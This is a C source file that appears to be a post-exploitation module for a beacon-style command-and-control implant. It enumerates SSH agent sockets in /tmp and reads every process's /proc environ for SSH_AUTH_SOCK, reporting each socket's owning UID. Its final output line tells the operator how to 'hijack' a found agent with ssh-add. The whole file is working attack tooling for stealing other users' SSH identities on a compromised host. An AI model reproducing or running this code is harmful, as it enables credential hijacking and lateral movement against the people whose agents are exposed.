/*
 * sshagent - enumerate SSH agent sockets on the system
 *
 * Searches /tmp for directories matching ssh-* and lists
 * agent.* sockets inside them.  Also checks SSH_AUTH_SOCK
 * in /proc/pid/environ for every running process.
 *
 * Output: socket path + owning UID from stat(2)
 */
#include <stdio.h>
#include <string.h>
#include <dirent.h>
#include <sys/stat.h>
#include "beacon.h"

static int startswith(const char* s, const char* prefix) {
    while (*prefix) {
        if (*s++ != *prefix++) return 0;
    }
    return 1;
}

/* scan /tmp/ssh-XXXXX/ directories for agent sockets */
static int scan_tmp_sockets(void) {
    DIR* tmp = opendir("/tmp");
    if (!tmp) return 0;

    int found = 0;
    struct dirent* ent;

    while ((ent = readdir(tmp)) != NULL) {
        if (!startswith(ent->d_name, "ssh-"))
            continue;

        char dirpath[128];
        snprintf(dirpath, sizeof(dirpath), "/tmp/%s", ent->d_name);

        struct stat dst;
        if (stat(dirpath, &dst) != 0 || !S_ISDIR(dst.st_mode))
            continue;

        DIR* d = opendir(dirpath);
        if (!d) continue;

        struct dirent* de;
        while ((de = readdir(d)) != NULL) {
            if (!startswith(de->d_name, "agent."))
                continue;

            char sockpath[256];
            snprintf(sockpath, sizeof(sockpath), "%s/%s", dirpath, de->d_name);

            struct stat st;
            if (stat(sockpath, &st) != 0) continue;
            if (!S_ISSOCK(st.st_mode))    continue;

            BeaconPrintf(CALLBACK_OUTPUT, "[SOCKET] %s  (uid %d)\n",
                         sockpath, (int)st.st_uid);
            found++;
        }
        closedir(d);
    }
    closedir(tmp);
    return found;
}

static int is_digit(char c) { return c >= '0' && c <= '9'; }

/* scan /proc/pid/environ for SSH_AUTH_SOCK= entries */
static int scan_proc_environ(void) {
    DIR* proc = opendir("/proc");
    if (!proc) return 0;

    int found = 0;
    struct dirent* ent;
    char path[64];
    char env[4096];

    while ((ent = readdir(proc)) != NULL) {
        if (!is_digit(ent->d_name[0]))
            continue;

        snprintf(path, sizeof(path), "/proc/%s/environ", ent->d_name);
        FILE* f = fopen(path, "rb");
        if (!f) continue;

        /* environ is NUL-separated key=value pairs */
        size_t n = fread(env, 1, sizeof(env) - 1, f);
        fclose(f);
        env[n] = '\0';

        size_t i = 0;
        while (i < n) {
            char* entry = env + i;
            size_t elen = strlen(entry);
            if (startswith(entry, "SSH_AUTH_SOCK=")) {
                char* val = entry + 14; /* strlen("SSH_AUTH_SOCK=") */
                BeaconPrintf(CALLBACK_OUTPUT,
                             "[PROC %s] SSH_AUTH_SOCK=%s\n",
                             ent->d_name, val);
                found++;
            }
            i += elen + 1;
        }
    }
    closedir(proc);
    return found;
}

void go(char* args, int len) {
    BeaconPrintf(CALLBACK_OUTPUT, "=== SSH Agent Socket Enumeration ===\n\n");

    BeaconPrintf(CALLBACK_OUTPUT, "-- /tmp ssh-* directories --\n");
    int s1 = scan_tmp_sockets();
    if (!s1)
        BeaconPrintf(CALLBACK_OUTPUT, "(none found)\n");

    BeaconPrintf(CALLBACK_OUTPUT, "\n-- /proc/pid/environ SSH_AUTH_SOCK --\n");
    int s2 = scan_proc_environ();
    if (!s2)
        BeaconPrintf(CALLBACK_OUTPUT, "(none found)\n");

    BeaconPrintf(CALLBACK_OUTPUT,
                 "\nTotal: %d socket(s) in /tmp, %d process(es) with SSH_AUTH_SOCK.\n",
                 s1, s2);
    if (s1 + s2 > 0)
        BeaconPrintf(CALLBACK_OUTPUT,
                     "[!] Set SSH_AUTH_SOCK=<path> then run ssh-add -l to hijack agent.\n");
}
